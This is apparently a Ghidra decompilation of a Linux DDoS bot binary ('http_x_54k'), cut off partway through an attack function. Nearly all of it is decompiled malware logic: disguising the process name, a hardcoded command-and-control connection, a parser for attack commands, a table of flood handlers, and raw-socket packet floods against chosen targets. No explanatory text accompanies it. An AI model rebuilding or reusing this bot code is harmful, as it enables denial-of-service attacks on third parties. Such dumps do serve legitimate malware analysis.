/*
 * Decompilato con Ghidra 11.4.3
 * Programma: http_x_54k
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// ---- FUN_00401000 @ 00401000 ----

undefined8 FUN_00401000(void)

{
  undefined8 in_RAX;
  
  return in_RAX;
}

// ---- FUN_00401040 @ 00401040 ----
undefined8 FUN_00401040(uint param_1,undefined8 *param_2)

{
  undefined1 uVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  long lVar8;
  int iVar9;
  ulong uVar10;
  ulong *puVar11;
  byte bVar12;
  ushort uStack_612;
  undefined8 uStack_610;
  undefined8 uStack_608;
  int iStack_600;
  undefined1 uStack_5fc;
  undefined1 uStack_5fb;
  undefined8 uStack_5f8;
  undefined1 uStack_5f0;
  undefined8 uStack_5e8;
  undefined1 auStack_5e0 [32];
  undefined1 auStack_5c0 [128];
  ulong auStack_540 [16];
  ulong auStack_4c0 [16];
  uint auStack_440 [258];
  ulong uStack_38;
  
  bVar12 = 0;
  uVar10 = (ulong)param_1;
  FUN_004069e0();
  FUN_004069f0();
  FUN_0040bc50();
  FUN_0040a250();
  uStack_38 = uVar10;
  FUN_004052e3();
  FUN_00409540(auStack_5c0);
  FUN_004094f0(auStack_5c0,2);
  FUN_004095e0(0,auStack_5c0,0);
  FUN_00409550(0x11,1);
  FUN_00409550(5,FUN_004050a8);
  DAT_0040e740 = FUN_00406346();
  _DAT_0040e790 = 2;
  _DAT_0040e794 = FUN_00408d50(0x730b6f0b);
  _DAT_0040e792 = FUN_00408d60(0x16);
  FUN_00405bcd();
  PTR_FUN_0040e058 = FUN_004050dd;
  FUN_00405188();
  FUN_00406242(auStack_5e0,0x20);
  if ((param_1 == 2) && (iVar2 = FUN_004061f2(param_2[1]), iVar2 < 0x20)) {
    FUN_0040620f(auStack_5e0,param_2[1]);
    uVar3 = FUN_004061f2(param_2[1]);
    FUN_00406242(param_2[1],uVar3);
  }
  FUN_0040620f(*param_2,"/var/Sofia");
  FUN_00406ce0(0xf,"/var/Sofia");
  iVar2 = FUN_004061f2("Hello, World!");
  FUN_00409f40(1,"Hello, World!",(long)iVar2);
  FUN_00409f40(1,&DAT_0040c0fd,1);
  FUN_00409550(0x11);
  iVar2 = FUN_00409140();
  if (0 < iVar2) {
    return 0;
  }
  iVar4 = FUN_00409ec0();
  iVar2 = 0;
  FUN_00409db0(0);
  FUN_00409db0(1);
  FUN_00409db0(2);
  FUN_00405340();
  FUN_004017c7();
LAB_00401202:
  while( true ) {
    do {
      puVar11 = auStack_540;
      for (lVar8 = 0x20; lVar8 != 0; lVar8 = lVar8 + -1) {
        *(undefined4 *)puVar11 = 0;
        puVar11 = (ulong *)((long)puVar11 + ((ulong)bVar12 * -2 + 1) * 4);
      }
      puVar11 = auStack_4c0;
      for (lVar8 = 0x20; lVar8 != 0; lVar8 = lVar8 + -1) {
        *(undefined4 *)puVar11 = 0;
        puVar11 = (ulong *)((long)puVar11 + ((ulong)bVar12 * -2 + 1) * 4);
      }
      if (DAT_0040e064 != 0xffffffff) {
        auStack_540[(ulong)(long)(int)DAT_0040e064 >> 6] = 1L << ((byte)DAT_0040e064 & 0x3f);
      }
      if ((DAT_0040e060 == 0xffffffff) &&
         (DAT_0040e060 = FUN_00409020(2,1,0), DAT_0040e060 != 0xffffffff)) {
        uVar5 = FUN_00406a30(DAT_0040e060,3,0);
        FUN_00406a30(DAT_0040e060,4,uVar5 | 0x800);
        (*(code *)PTR_FUN_0040e058)();
        DAT_0040e0ac = '\x01';
        FUN_00408cb0(DAT_0040e060,&DAT_0040e790,0x10);
      }
      uVar10 = 1L << ((byte)DAT_0040e060 & 0x3f);
      if (DAT_0040e0ac == '\0') {
        auStack_540[(ulong)(long)(int)DAT_0040e060 >> 6] =
             auStack_540[(ulong)(long)(int)DAT_0040e060 >> 6] | uVar10;
      }
      else {
        auStack_4c0[(ulong)(long)(int)DAT_0040e060 >> 6] =
             auStack_4c0[(ulong)(long)(int)DAT_0040e060 >> 6] | uVar10;
      }
      uStack_610 = 10;
      uVar5 = DAT_0040e060;
      if ((int)DAT_0040e060 < (int)DAT_0040e064) {
        uVar5 = DAT_0040e064;
      }
      uStack_608 = 0;
      iVar6 = FUN_00409370(uVar5 + 1,auStack_540,auStack_4c0,0,&uStack_610);
    } while (iVar6 == -1);
    if (iVar6 == 0) {
      iVar6 = iVar2 + 1;
      auStack_440[0] = auStack_440[0] & 0xffff0000;
      iVar9 = iVar2 % 6;
      iVar2 = iVar6;
      if (iVar9 == 0) {
        FUN_00408fa0(DAT_0040e060,auStack_440,2);
      }
    }
    if ((DAT_0040e064 != 0xffffffff) &&
       ((auStack_540[(ulong)(long)(int)DAT_0040e064 >> 6] >> ((ulong)DAT_0040e064 & 0x3f) & 1) != 0)
       ) {
      iStack_600 = 0x10;
      FUN_00408c40((ulong)DAT_0040e064,auStack_440,&iStack_600);
      FUN_0040508d();
      FUN_004055aa();
      FUN_004018cb();
      FUN_004094c0(-iVar4);
      FUN_00401040(0);
    }
    uVar10 = (ulong)DAT_0040e060;
    if (DAT_0040e0ac == '\0') goto LAB_004014ca;
    DAT_0040e0ac = '\0';
    if ((auStack_4c0[(ulong)(long)(int)DAT_0040e060 >> 6] >> (uVar10 & 0x3f) & 1) == 0) break;
    auStack_440[0] = 4;
    iStack_600 = 0;
    FUN_00408d20(uVar10,1,4,&iStack_600,auStack_440);
    if (iStack_600 == 0) {
      uVar1 = FUN_004061f2(auStack_5e0);
      uStack_612 = CONCAT11(uStack_612._1_1_,uVar1);
      DAT_0040e740 = FUN_00406346();
      FUN_00408fa0(DAT_0040e060,&DAT_0040c217,4,0x4000);
      FUN_00408fa0(DAT_0040e060,&uStack_612,1,0x4000);
      if ((char)uStack_612 != '\0') {
        FUN_00408fa0(DAT_0040e060,auStack_5e0,(char)uStack_612,0x4000);
      }
    }
    else {
      FUN_00409db0(DAT_0040e060);
      DAT_0040e060 = 0xffffffff;
      uVar10 = FUN_004055fd();
      FUN_00409ee0((int)((uVar10 & 0xffffffff) % 10) + 1);
    }
  }
  goto LAB_00401522;
LAB_004014ca:
  if ((DAT_0040e060 == 0xffffffff) ||
     ((auStack_540[(ulong)(long)(int)DAT_0040e060 >> 6] >> (uVar10 & 0x3f) & 1) == 0))
  goto LAB_00401202;
  piVar7 = (int *)FUN_004069c0();
  *piVar7 = 0;
  iVar6 = FUN_00408f50(DAT_0040e060,&uStack_612,2,0x4002);
  if (iVar6 != -1) {
    if (iVar6 == 0) goto LAB_00401522;
    if (uStack_612 == 0) {
      FUN_00408f50(DAT_0040e060,&uStack_612,2,0x4000);
      goto LAB_00401202;
    }
    uStack_612 = FUN_00408f40();
    if (0x400 < uStack_612) {
      FUN_00409db0(DAT_0040e060);
      DAT_0040e060 = 0xffffffff;
    }
    *piVar7 = 0;
    iVar6 = FUN_00408f50(DAT_0040e060,auStack_440,uStack_612,0x4002);
    if (iVar6 != -1) {
      if (iVar6 != 0) {
        FUN_00408f50(DAT_0040e060,&uStack_612,2,0x4000);
        uStack_612 = FUN_00408f40(uStack_612);
        if (1 < uStack_612) {
          uStack_612 = uStack_612 - 2;
        }
        FUN_00408f50(DAT_0040e060,auStack_440,uStack_612,0x4000);
        iVar6 = FUN_00401a5f(auStack_440,uStack_612,&iStack_600);
        if (iVar6 == 0) {
          FUN_004018fb(iStack_600,uStack_5fc,uStack_5fb,uStack_5f8,uStack_5f0,uStack_5e8);
          thunk_FUN_004073b0(uStack_5f8);
        }
        goto LAB_00401202;
      }
      goto LAB_00401522;
    }
  }
  if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_00401202;
LAB_00401522:
  FUN_004050b7();
  goto LAB_00401202;
}

// ---- FUN_0040105f @ 0040105f ----
undefined8 FUN_0040105f(int param_1,undefined8 *param_2)

{
  undefined1 uVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int *piVar7;
  long lVar8;
  int iVar9;
  ulong uVar10;
  ulong *puVar11;
  byte bVar12;
  ushort local_60a;
  undefined8 local_608;
  undefined8 local_600;
  int local_5f8;
  undefined1 local_5f4;
  undefined1 local_5f3;
  undefined8 local_5f0;
  undefined1 local_5e8;
  undefined8 local_5e0;
  undefined1 local_5d8 [32];
  undefined1 local_5b8 [128];
  ulong local_538 [16];
  ulong local_4b8 [16];
  uint local_438 [258];
  
  bVar12 = 0;
  FUN_004052e3();
  FUN_00409540(local_5b8);
  FUN_004094f0(local_5b8,2);
  FUN_004095e0(0,local_5b8,0);
  FUN_00409550(0x11,1);
  FUN_00409550(5,FUN_004050a8);
  DAT_0040e740 = FUN_00406346();
  _DAT_0040e790 = 2;
  _DAT_0040e794 = FUN_00408d50(0x730b6f0b);
  _DAT_0040e792 = FUN_00408d60(0x16);
  FUN_00405bcd();
  PTR_FUN_0040e058 = FUN_004050dd;
  FUN_00405188();
  FUN_00406242(local_5d8,0x20);
  if ((param_1 == 2) && (iVar2 = FUN_004061f2(param_2[1]), iVar2 < 0x20)) {
    FUN_0040620f(local_5d8,param_2[1]);
    uVar3 = FUN_004061f2(param_2[1]);
    FUN_00406242(param_2[1],uVar3);
  }
  FUN_0040620f(*param_2,"/var/Sofia");
  FUN_00406ce0(0xf,"/var/Sofia");
  iVar2 = FUN_004061f2("Hello, World!");
  FUN_00409f40(1,"Hello, World!",(long)iVar2);
  FUN_00409f40(1,&DAT_0040c0fd,1);
  FUN_00409550(0x11);
  iVar2 = FUN_00409140();
  if (0 < iVar2) {
    return 0;
  }
  iVar4 = FUN_00409ec0();
  iVar2 = 0;
  FUN_00409db0(0);
  FUN_00409db0(1);
  FUN_00409db0(2);
  FUN_00405340();
  FUN_004017c7();
LAB_00401202:
  while( true ) {
    do {
      puVar11 = local_538;
      for (lVar8 = 0x20; lVar8 != 0; lVar8 = lVar8 + -1) {
        *(undefined4 *)puVar11 = 0;
        puVar11 = (ulong *)((long)puVar11 + ((ulong)bVar12 * -2 + 1) * 4);
      }
      puVar11 = local_4b8;
      for (lVar8 = 0x20; lVar8 != 0; lVar8 = lVar8 + -1) {
        *(undefined4 *)puVar11 = 0;
        puVar11 = (ulong *)((long)puVar11 + ((ulong)bVar12 * -2 + 1) * 4);
      }
      if (DAT_0040e064 != 0xffffffff) {
        local_538[(ulong)(long)(int)DAT_0040e064 >> 6] = 1L << ((byte)DAT_0040e064 & 0x3f);
      }
      if ((DAT_0040e060 == 0xffffffff) &&
         (DAT_0040e060 = FUN_00409020(2,1,0), DAT_0040e060 != 0xffffffff)) {
        uVar5 = FUN_00406a30(DAT_0040e060,3,0);
        FUN_00406a30(DAT_0040e060,4,uVar5 | 0x800);
        (*(code *)PTR_FUN_0040e058)();
        DAT_0040e0ac = '\x01';
        FUN_00408cb0(DAT_0040e060,&DAT_0040e790,0x10);
      }
      uVar10 = 1L << ((byte)DAT_0040e060 & 0x3f);
      if (DAT_0040e0ac == '\0') {
        local_538[(ulong)(long)(int)DAT_0040e060 >> 6] =
             local_538[(ulong)(long)(int)DAT_0040e060 >> 6] | uVar10;
      }
      else {
        local_4b8[(ulong)(long)(int)DAT_0040e060 >> 6] =
             local_4b8[(ulong)(long)(int)DAT_0040e060 >> 6] | uVar10;
      }
      local_608 = 10;
      uVar5 = DAT_0040e060;
      if ((int)DAT_0040e060 < (int)DAT_0040e064) {
        uVar5 = DAT_0040e064;
      }
      local_600 = 0;
      iVar6 = FUN_00409370(uVar5 + 1,local_538,local_4b8,0,&local_608);
    } while (iVar6 == -1);
    if (iVar6 == 0) {
      iVar6 = iVar2 + 1;
      local_438[0] = local_438[0] & 0xffff0000;
      iVar9 = iVar2 % 6;
      iVar2 = iVar6;
      if (iVar9 == 0) {
        FUN_00408fa0(DAT_0040e060,local_438,2);
      }
    }
    if ((DAT_0040e064 != 0xffffffff) &&
       ((local_538[(ulong)(long)(int)DAT_0040e064 >> 6] >> ((ulong)DAT_0040e064 & 0x3f) & 1) != 0))
    {
      local_5f8 = 0x10;
      FUN_00408c40((ulong)DAT_0040e064,local_438,&local_5f8);
      FUN_0040508d();
      FUN_004055aa();
      FUN_004018cb();
      FUN_004094c0(-iVar4);
      FUN_00401040(0);
    }
    uVar10 = (ulong)DAT_0040e060;
    if (DAT_0040e0ac == '\0') goto LAB_004014ca;
    DAT_0040e0ac = '\0';
    if ((local_4b8[(ulong)(long)(int)DAT_0040e060 >> 6] >> (uVar10 & 0x3f) & 1) == 0) break;
    local_438[0] = 4;
    local_5f8 = 0;
    FUN_00408d20(uVar10,1,4,&local_5f8,local_438);
    if (local_5f8 == 0) {
      uVar1 = FUN_004061f2(local_5d8);
      local_60a = CONCAT11(local_60a._1_1_,uVar1);
      DAT_0040e740 = FUN_00406346();
      FUN_00408fa0(DAT_0040e060,&DAT_0040c217,4,0x4000);
      FUN_00408fa0(DAT_0040e060,&local_60a,1,0x4000);
      if ((char)local_60a != '\0') {
        FUN_00408fa0(DAT_0040e060,local_5d8,(char)local_60a,0x4000);
      }
    }
    else {
      FUN_00409db0(DAT_0040e060);
      DAT_0040e060 = 0xffffffff;
      uVar10 = FUN_004055fd();
      FUN_00409ee0((int)((uVar10 & 0xffffffff) % 10) + 1);
    }
  }
  goto LAB_00401522;
LAB_004014ca:
  if ((DAT_0040e060 == 0xffffffff) ||
     ((local_538[(ulong)(long)(int)DAT_0040e060 >> 6] >> (uVar10 & 0x3f) & 1) == 0))
  goto LAB_00401202;
  piVar7 = (int *)FUN_004069c0();
  *piVar7 = 0;
  iVar6 = FUN_00408f50(DAT_0040e060,&local_60a,2,0x4002);
  if (iVar6 != -1) {
    if (iVar6 == 0) goto LAB_00401522;
    if (local_60a == 0) {
      FUN_00408f50(DAT_0040e060,&local_60a,2,0x4000);
      goto LAB_00401202;
    }
    local_60a = FUN_00408f40();
    if (0x400 < local_60a) {
      FUN_00409db0(DAT_0040e060);
      DAT_0040e060 = 0xffffffff;
    }
    *piVar7 = 0;
    iVar6 = FUN_00408f50(DAT_0040e060,local_438,local_60a,0x4002);
    if (iVar6 != -1) {
      if (iVar6 != 0) {
        FUN_00408f50(DAT_0040e060,&local_60a,2,0x4000);
        local_60a = FUN_00408f40(local_60a);
        if (1 < local_60a) {
          local_60a = local_60a - 2;
        }
        FUN_00408f50(DAT_0040e060,local_438,local_60a,0x4000);
        iVar6 = FUN_00401a5f(local_438,local_60a,&local_5f8);
        if (iVar6 == 0) {
          FUN_004018fb(local_5f8,local_5f4,local_5f3,local_5f0,local_5e8,local_5e0);
          thunk_FUN_004073b0(local_5f0);
        }
        goto LAB_00401202;
      }
      goto LAB_00401522;
    }
  }
  if ((*piVar7 == 0xb) || (*piVar7 == 4)) goto LAB_00401202;
LAB_00401522:
  FUN_004050b7();
  goto LAB_00401202;
}

// ---- entry @ 00401668 ----

void processEntry entry(void)

{
  FUN_00401680();
  FUN_00406910(FUN_0040105f,*(undefined4 *)register0x00000020,
               (undefined4 *)((long)register0x00000020 + 8),FUN_00401000,FUN_0040bcd0,0);
  return;
}

// ---- FUN_00401680 @ 00401680 ----

void FUN_00401680(undefined4 *param_1)

{
  FUN_00406910(FUN_0040105f,*param_1,param_1 + 2,FUN_00401000,FUN_0040bcd0,0);
  return;
}

// ---- FUN_004016b0 @ 004016b0 ----
void FUN_004016b0(void)

{
  return;
}

// ---- FUN_004016e0 @ 004016e0 ----
void FUN_004016e0(void)

{
  return;
}

// ---- FUN_00401720 @ 00401720 ----

void FUN_00401720(void)

{
  if (DAT_0040e080 == '\0') {
    if (DAT_0040dfd8 != 0) {
      func_0x00000000(PTR_LOOP_0040e000);
    }
    FUN_004016b0();
    DAT_0040e080 = 1;
    return;
  }
  return;
}

// ---- thunk_FUN_004016e0 @ 00401760 ----

void thunk_FUN_004016e0(void)

{
  FUN_004016e0();
  return;
}

// ---- FUN_00401769 @ 00401769 ----

void FUN_00401769(undefined1 param_1,undefined8 param_2)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  puVar2 = (undefined8 *)FUN_00406d80(1,0x10);
  uVar1 = DAT_0040e098;
  *(undefined1 *)(puVar2 + 1) = param_1;
  *puVar2 = param_2;
  DAT_0040e098 = thunk_FUN_0040acd0(uVar1,(ulong)DAT_0040e0a0 * 8 + 8);
  *(undefined8 **)(DAT_0040e098 + (ulong)DAT_0040e0a0 * 8) = puVar2;
  DAT_0040e0a0 = DAT_0040e0a0 + 1;
  return;
}

// ---- FUN_004017c7 @ 004017c7 ----

undefined1 FUN_004017c7(void)

{
  FUN_00401769(1,FUN_00403d34);
  FUN_00401769(4,FUN_004040a7);
  FUN_00401769(9,thunk_FUN_00402fc6);
  FUN_00401769(2,FUN_00402b38);
  FUN_00401769(3,FUN_00402fc6);
  FUN_00401769(5,FUN_0040369f);
  FUN_00401769(6,FUN_00403891);
  FUN_00401769(10,FUN_00401e13);
  FUN_00401769(7,FUN_004034c0);
  FUN_00401769(8,FUN_004028af);
  FUN_00401769(0xb,FUN_00404864);
  FUN_00401769(0xd,FUN_00404297);
  FUN_00401769(0xc,FUN_00404d2b);
  FUN_00401769(0xe,FUN_0040243d);
  FUN_00401769(0xf,FUN_00401ca8);
  return 1;
}

// ---- FUN_004018cb @ 004018cb ----

undefined8 FUN_004018cb(void)

{
  undefined8 in_RCX;
  int *piVar1;
  int *piVar2;
  
  piVar1 = &DAT_0040e088;
  do {
    if (*piVar1 != 0) {
      FUN_004094c0(*piVar1,9);
    }
    piVar2 = piVar1 + 1;
    *piVar1 = 0;
    piVar1 = piVar2;
  } while (piVar2 != (int *)&DAT_0040e094);
  return in_RCX;
}

// ---- FUN_004018fb @ 004018fb ----
undefined8
FUN_004018fb(undefined4 param_1,char param_2,undefined1 param_3,long param_4,undefined1 param_5,
            long param_6)

{
  undefined8 *puVar1;
  undefined4 uVar2;
  long lVar3;
  undefined8 in_R10;
  undefined1 auVar4 [16];
  
  lVar3 = param_4;
  _DAT_0040e750 = FUN_00409140();
  if ((_DAT_0040e750 == -1) || (0 < _DAT_0040e750)) {
    return in_R10;
  }
  _DAT_0040e744 = FUN_00409140();
  if (_DAT_0040e744 == -1) goto LAB_0040196b;
  if (_DAT_0040e744 == 0) {
    FUN_00409ee0(param_1);
    uVar2 = FUN_00409e10();
    FUN_004094c0(uVar2,9);
    goto LAB_0040196b;
  }
  auVar4 = ZEXT116(DAT_0040e0a0) << 0x40;
  lVar3 = DAT_0040e098;
LAB_00401972:
  if (auVar4._0_4_ < auVar4._8_4_) goto code_r0x00401976;
  goto LAB_00401993;
code_r0x00401976:
  puVar1 = *(undefined8 **)(lVar3 + auVar4._0_8_ * 8);
  auVar4._8_8_ = auVar4._8_8_;
  auVar4._0_8_ = auVar4._0_8_ + 1;
  if (*(char *)(puVar1 + 1) == param_2) {
    lVar3 = param_6;
    (*(code *)*puVar1)(param_3,param_4,param_5);
LAB_00401993:
    FUN_00409ee0(5);
LAB_0040196b:
    auVar4 = FUN_00401040(0);
  }
  goto LAB_00401972;
}

// ---- FUN_004019ab @ 004019ab ----

undefined8 FUN_004019ab(byte param_1,undefined8 *param_2,char param_3,undefined8 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(char *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- FUN_004019cd @ 004019cd ----

undefined1  [16]
FUN_004019cd(undefined1 param_1,undefined8 param_2,undefined1 param_3,uint param_4,
            undefined8 param_5)

{
  long lVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  
  uVar2 = (ulong)param_4;
  lVar1 = FUN_004019ab(param_1,param_2,param_3,0,param_5,uVar2);
  if (lVar1 == 0) {
    uVar2 = uVar2 & 0xffffffff;
  }
  else {
    uVar2 = FUN_004096c0(lVar1,0,10);
  }
  auVar3._8_8_ = param_5;
  auVar3._0_8_ = uVar2;
  return auVar3;
}

// ---- FUN_004019fb @ 004019fb ----

ulong FUN_004019fb(undefined1 param_1,undefined8 param_2,undefined1 param_3,uint param_4,
                  undefined8 param_5)

{
  ulong uVar1;
  undefined1 auVar2 [16];
  
  uVar1 = (ulong)param_4;
  auVar2 = FUN_004019ab(param_1,param_2,param_3,0,param_5,uVar1);
  if (auVar2._0_8_ != 0) {
    uVar1 = FUN_00408d70(auVar2._0_8_,param_2,auVar2._8_8_,param_5);
    return uVar1;
  }
  return uVar1 & 0xffffffff;
}

// ---- FUN_00401a21 @ 00401a21 ----

void FUN_00401a21(long *param_1,uint param_2)

{
  long *plVar1;
  
  if (param_1 != (long *)0x0) {
    for (plVar1 = param_1; plVar1 != param_1 + (ulong)param_2 * 2; plVar1 = plVar1 + 2) {
      if (*plVar1 != 0) {
        thunk_FUN_004073b0();
      }
    }
    thunk_FUN_004073b0(param_1);
    return;
  }
  return;
}

// ---- FUN_00401a5f @ 00401a5f ----

undefined8 FUN_00401a5f(undefined4 *param_1,uint param_2,undefined4 *param_3)

{
  undefined1 *puVar1;
  byte bVar2;
  undefined1 uVar3;
  char cVar4;
  undefined4 uVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined8 uVar8;
  uint uVar9;
  undefined4 *puVar10;
  undefined8 *puVar11;
  undefined1 *puVar12;
  long lVar13;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  uVar5 = FUN_00408f30(*param_1);
  *param_3 = uVar5;
  if ((param_2 != 4) && (*(undefined1 *)(param_3 + 1) = *(undefined1 *)(param_1 + 1), param_2 != 5))
  {
    puVar10 = (undefined4 *)((long)param_1 + 6);
    bVar2 = *(byte *)((long)param_1 + 5);
    *(byte *)((long)param_3 + 5) = bVar2;
    if ((bVar2 != 0) && ((uint)bVar2 * 5 <= param_2 - 6)) {
      puVar7 = (undefined2 *)FUN_00406d80((uint)bVar2,0x18);
      uVar9 = 0;
      *(undefined2 **)(param_3 + 2) = puVar7;
      do {
        uVar5 = *puVar10;
        uVar3 = *(undefined1 *)(puVar10 + 1);
        uVar9 = uVar9 + 1;
        *puVar7 = 2;
        puVar10 = (undefined4 *)((long)puVar10 + 5);
        *(undefined4 *)(puVar7 + 8) = uVar5;
        *(undefined1 *)(puVar7 + 10) = uVar3;
        *(undefined4 *)(puVar7 + 2) = uVar5;
        puVar7 = puVar7 + 0xc;
      } while (uVar9 < bVar2);
      lVar13 = (ulong)(bVar2 - 1) * 5;
      iVar6 = (uint)bVar2 * -5 + (param_2 - 6);
      if (iVar6 != 0) {
        cVar4 = *(char *)((long)param_1 + lVar13 + 0xb);
        *(char *)(param_3 + 4) = cVar4;
        if (cVar4 != '\0') {
          puVar12 = (undefined1 *)((long)param_1 + lVar13 + 0xc);
          iVar6 = iVar6 + -1;
          lVar13 = 0;
          uVar8 = FUN_00406d80(cVar4,0x10);
          *(undefined8 *)(param_3 + 6) = uVar8;
          while ((uint)lVar13 < (uint)*(byte *)(param_3 + 4)) {
            if (iVar6 == 0) goto LAB_00401bc0;
            puVar11 = (undefined8 *)(lVar13 * 0x10 + *(long *)(param_3 + 6));
            *(undefined1 *)(puVar11 + 1) = *puVar12;
            if (iVar6 == 1) goto LAB_00401bc0;
            bVar2 = puVar12[1];
            puVar1 = puVar12 + 2;
            lVar13 = lVar13 + 1;
            if (iVar6 - 2U < (uint)bVar2) goto LAB_00401bc0;
            puVar12 = puVar1 + bVar2;
            iVar6 = (iVar6 - 2U) - (uint)bVar2;
            uVar8 = FUN_00406d80(bVar2 + 1,1);
            *puVar11 = uVar8;
            FUN_004061fa(uVar8,puVar1,(ulong)bVar2);
          }
        }
        return 0;
      }
LAB_00401bc0:
      thunk_FUN_004073b0(*(undefined8 *)(param_3 + 2));
      FUN_00401a21(*(undefined8 *)(param_3 + 6),*(undefined1 *)(param_3 + 4));
    }
  }
  return 0xffffffff;
}

// ---- FUN_00401bec @ 00401bec ----

uint FUN_00401bec(long param_1,uint param_2)

{
  long lVar1;
  ulong uVar2;
  
  uVar2 = 0;
  for (lVar1 = 0; 1 < param_2 - (int)lVar1; lVar1 = lVar1 + 2) {
    uVar2 = uVar2 + *(ushort *)(param_1 + lVar1);
  }
  if ((param_2 >> 1) * -2 + param_2 == 1) {
    uVar2 = uVar2 + (long)*(char *)(param_1 + (ulong)(param_2 >> 1) * 2);
  }
  lVar1 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~((int)((ulong)lVar1 >> 0x10) + (int)lVar1);
}

// ---- FUN_00401c35 @ 00401c35 ----

undefined1  [16]
FUN_00401c35(long param_1,ushort *param_2,uint param_3,int param_4,undefined8 param_5)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  undefined1 auVar6 [16];
  
  iVar5 = 0;
  uVar4 = *(uint *)(param_1 + 0xc);
  uVar2 = *(uint *)(param_1 + 0x10);
  while( true ) {
    if (param_4 < 2) break;
    uVar1 = *param_2;
    param_4 = param_4 + -2;
    param_2 = param_2 + 1;
    iVar5 = iVar5 + (uint)uVar1;
  }
  if (param_4 == 1) {
    iVar5 = iVar5 + (uint)(byte)*param_2;
  }
  uVar3 = FUN_00408d60(*(undefined1 *)(param_1 + 9));
  uVar4 = (uVar2 >> 0x10) + (param_3 & 0xffff) + (uVar4 >> 0x10) + (uVar4 & 0xffff) +
          (uVar2 & 0xffff) + iVar5;
  do {
    uVar3 = (uVar3 & 0xffff) + uVar4;
    uVar4 = uVar3 >> 0x10;
  } while (uVar4 != 0);
  auVar6._0_4_ = ~uVar3;
  auVar6._4_4_ = 0;
  auVar6._8_8_ = param_5;
  return auVar6;
}

// ---- FUN_00401ca8 @ 00401ca8 ----

void FUN_00401ca8(uint param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined4 *puVar1;
  undefined2 uVar2;
  short sVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  byte *pbVar10;
  undefined4 *puVar11;
  long lVar12;
  undefined2 local_58;
  undefined2 local_56;
  undefined4 local_54;
  undefined2 local_48;
  undefined2 local_46;
  undefined4 local_44;
  
  puVar9 = (undefined4 *)FUN_00406d80((ulong)(param_1 & 0xff),4);
  uVar2 = FUN_004019cd(param_3,param_4,7,0xffff);
  sVar3 = FUN_004019cd(param_3,param_4,6,0xffff);
  if (sVar3 == -1) {
    uVar4 = FUN_004055fd();
  }
  else {
    uVar4 = FUN_00408d60(sVar3);
  }
  pbVar10 = (byte *)(param_2 + 0x14);
  for (lVar12 = 0; (int)lVar12 < (int)(param_1 & 0xff); lVar12 = lVar12 + 1) {
    iVar5 = FUN_00409020(2,2,0);
    puVar9[lVar12] = iVar5;
    if (iVar5 == -1) {
      FUN_00401040(1);
    }
    local_58 = 2;
    local_54 = 0;
    local_56 = uVar4;
    FUN_00408c80(iVar5,&local_58,0x10);
    local_48 = 2;
    local_46 = FUN_00408d60(uVar2);
    uVar8 = *(undefined4 *)(pbVar10 + -4);
    if (*pbVar10 < 0x20) {
      iVar6 = FUN_00408f30();
      uVar7 = FUN_004055fd();
      uVar8 = FUN_00408d50(iVar6 + (uVar7 >> (*pbVar10 & 0x1f)));
    }
    pbVar10 = pbVar10 + 0x18;
    local_44 = uVar8;
    FUN_00408cb0(iVar5,&local_48,0x10);
  }
  puVar1 = puVar9;
  do {
    do {
      puVar11 = puVar1;
      puVar1 = puVar9;
    } while (puVar11 == puVar9 + (param_1 & 0xff));
    FUN_00408fa0(*puVar11,&DAT_0040e020,0x36,0x4000);
    puVar1 = puVar11 + 1;
  } while( true );
}

// ---- FUN_00401e13 @ 00401e13 ----
void FUN_00401e13(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  short sVar11;
  short sVar12;
  undefined2 uVar13;
  ushort uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  uint uVar18;
  int iVar19;
  undefined4 uVar20;
  long lVar21;
  long lVar22;
  undefined1 *puVar23;
  undefined4 *puVar24;
  long lVar25;
  int *piVar26;
  long lVar27;
  undefined1 *unaff_R12;
  int local_160 [2];
  undefined2 local_158;
  short local_156;
  int local_154;
  undefined1 local_148 [4];
  int local_144;
  undefined1 local_138 [20];
  short local_124;
  byte local_117;
  
  lVar21 = FUN_00406d80(param_1,0x10);
  lVar22 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar11 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,1);
  sVar12 = FUN_004019cd(param_3,param_4,7,0xffff);
  bVar4 = FUN_004019cd(param_3,param_4,0xb,0);
  bVar5 = FUN_004019cd(param_3,param_4,0xc,1);
  bVar6 = FUN_004019cd(param_3,param_4,0xd,1);
  bVar7 = FUN_004019cd(param_3,param_4,0xe,0);
  bVar8 = FUN_004019cd(param_3,param_4,0xf,0);
  bVar9 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar15 = FUN_004019cd(param_3,param_4,0,0x300);
  cVar10 = FUN_004019cd(param_3,param_4,1,1);
  iVar16 = FUN_00409020(2,3,6);
  if (iVar16 == -1) {
    do {
      FUN_00409ee0(1);
    } while( true );
  }
  local_160[0] = 1;
  iVar17 = FUN_00408ff0(iVar16,0,3,local_160,4);
  if (iVar17 == -1) {
    FUN_00409db0(iVar16);
    do {
      FUN_00409ee0(1);
    } while( true );
  }
  local_160[0] = 0;
  do {
    if ((int)(uint)param_1 <= local_160[0]) {
      do {
